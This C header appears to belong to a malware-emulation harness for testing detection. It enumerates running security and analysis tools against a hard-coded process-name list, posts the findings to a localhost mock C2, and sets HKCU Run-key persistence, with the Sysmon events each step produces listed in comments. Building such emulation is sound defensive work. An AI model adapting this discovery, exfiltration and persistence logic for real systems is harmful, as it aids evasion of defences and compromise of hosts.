/*
 * effect_secsoft.h — g5 effect block: security-software discovery (T1518.001)
 * + persistence + mock-C2 exfil, as one generic helper.
 *
 * Include order (mandatory):
 *     #define EFFECT_ENABLE_REGISTRY      // persistence via HKCU Run
 *     #include "../shared/effect.h"
 *     #include "../shared/effect_net.h"
 *     #include "../shared/effect_secsoft.h"
 *
 * effect_scan_secsoft() takes its own process snapshot so samples whose
 * technique does not collect process names (sysinfo, adapters, registry
 * queries) still produce the same observable g5 effect set as g5_01.
 * It uses the direct Toolhelp32 APIs (kernel32), so it is only for the
 * plain-IAT g5 samples — never include it in g3-style resolved-pointer
 * builds.
 *
 * Per-call observable surface:
 *   Event 11  findings file          %TEMP%\c1_findings_<sid>.txt
 *   Event 13  Run value set          HKCU\...\Run\<value_name>  (Event 12 on
 *                                    first-time subkey creation)
 *   network   HTTP POST              127.0.0.1:8002/recon (mock C2)
 *
 * Receipt outcomes: security_tools_enumerated (hits > 0),
 * persistence_established, data_exfiltrated (round-trip success).
 */

#ifndef C1_EFFECT_SECSOFT_H
#define C1_EFFECT_SECSOFT_H

#include <tlhelp32.h>
#include <stdio.h>
#include <string.h>

#define SEC_TOOL_MAX (sizeof(SEC_TOOLS) / sizeof(SEC_TOOLS[0]))

/* Hard-coded security/analysis tool names (T1518.001, DarkGate/RogueRobin style). */
static const char *SEC_TOOLS[] = {
    "MsMpEng.exe", "MsSense.exe", "Sysmon64.exe", "Sysmon.exe",
    "wireshark.exe", "procmon64.exe", "procmon.exe", "procexp64.exe",
    "procexp.exe", "autoruns64.exe", "autorunsc64.exe", "x64dbg.exe",
    "x32dbg.exe", "idaq64.exe", "idaq.exe", "ollydbg.exe",
    "fiddler.exe", "tcpdump.exe", "pestudio.exe", "die.exe"
};

/* Case-insensitive match of a process name against the tool list. */
static int sec_tool_match(const char *name) {
    for (size_t i = 0; i < SEC_TOOL_MAX; i++) {
        if (_stricmp(name, SEC_TOOLS[i]) == 0) return 1;
    }
    return 0;
}

/*
 * Full g5 effect sequence. Returns the number of security tools matched
 * (>= 0), or -1 when the process snapshot could not be taken.
 */
static int effect_scan_secsoft(const EFFECT_APIS *v,
                               const char *sample_id,
                               const char *value_name,
                               const char *target_path) {
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return -1;

    char hits[SEC_TOOL_MAX * 48];
    int  nhits = 0;
    hits[0] = '\0';

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);
    if (Process32First(hSnap, &pe)) {
        do {
            if (sec_tool_match(pe.szExeFile)) {
                if (nhits > 0) strncat(hits, ";", sizeof(hits) - strlen(hits) - 1);
                strncat(hits, pe.szExeFile, sizeof(hits) - strlen(hits) - 1);
                nhits++;
            }
        } while (Process32Next(hSnap, &pe));
    }
    CloseHandle(hSnap);

    fprintf(stderr, "[%s] Security tools found: %d\n", sample_id, nhits);

    if (nhits > 0) {
        char findings[SEC_TOOL_MAX * 48 + 64];
        snprintf(findings, sizeof(findings),
                 "SECSOFT %s N=%d: %s\n", sample_id, nhits, hits);
        size_t flen = strlen(findings);
        effect_stage_findings(v, sample_id, findings, flen);
        effect_secsoft_discovered(v, sample_id, nhits);
        if (effect_exfil_to_c2(sample_id, findings, flen) == 0) {
            fprintf(stderr, "[%s] Findings exfiltrated to mock C2.\n", sample_id);
        } else {
            fprintf(stderr, "[%s] Exfil round-trip failed (no receipt).\n", sample_id);
        }
    }

    if (effect_run_key_persistence(v, sample_id, value_name, target_path) != 0) {
        fprintf(stderr, "[%s] Run key persistence failed.\n", sample_id);
    }
    return nhits;
}

#endif /* C1_EFFECT_SECSOFT_H */
